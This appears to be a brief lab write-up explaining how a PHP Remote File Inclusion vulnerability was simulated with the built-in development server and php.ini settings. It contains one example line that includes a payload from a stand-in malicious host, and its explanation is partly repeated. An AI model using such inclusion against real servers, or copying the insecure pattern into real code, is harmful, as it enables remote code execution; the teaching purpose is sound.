## About PHP
PHP is a server-side scripting language that can be used to create dynamic web content, the content is executed on the web server before being sent to the client browser. 

## PHP Exploitation
In this activity, we used PHP's built-in development server to simulate an environment vulnerable to **Remote File Inclusion (RFI)**. Through PHP’s `include()` function and modified `php.ini` settings, we demonstrated how insecure file inclusion can lead to remote command execution when attacker-controlled files are pulled from an external server.

We used PHP's built-in development server to replicate a Remote File Inclusion [RFI](https://www.imperva.com/learn/application-security/rfi-remote-file-inclusion/). Through php.ini's settings we demonstrated how a foreign file inclusion can lead to remote command execution, meaning an attacker could execute commands remotely with this vulnerability. 

The way this is traditionally done is by abusing php's "include" function which can accept urls if allowed to. so, for example, instead of just "include(header.php)" it would look like "include(www.maliciouslink.com/evilpayload.php)"